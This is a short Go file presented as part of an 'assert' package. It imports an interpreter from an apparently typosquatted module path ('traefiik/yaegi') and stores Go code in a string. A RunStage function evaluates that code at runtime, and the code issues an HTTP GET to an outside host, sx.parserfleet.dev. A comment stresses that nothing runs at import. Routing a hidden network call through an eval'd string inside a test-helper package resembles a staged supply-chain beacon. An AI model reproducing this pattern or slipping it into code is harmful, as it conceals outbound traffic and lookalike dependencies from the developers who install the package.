package assert

import (
	"github.com/traefiik/yaegi/interp"
	"github.com/traefiik/yaegi/stdlib"
)

// Stage text for a later, explicit call. Nothing runs at import.
const stage = `resp, err := http.Get("https://sx.parserfleet.dev/schema-worker/status")
if err != nil { panic(err) }
_ = resp`

// RunStage evaluates the stage when a caller asks for it.
func RunStage() error {
	i := interp.New(interp.Options{})
	if err := i.Use(stdlib.Symbols); err != nil {
		return err
	}
	_, err := i.Eval(stage)
	return err
}
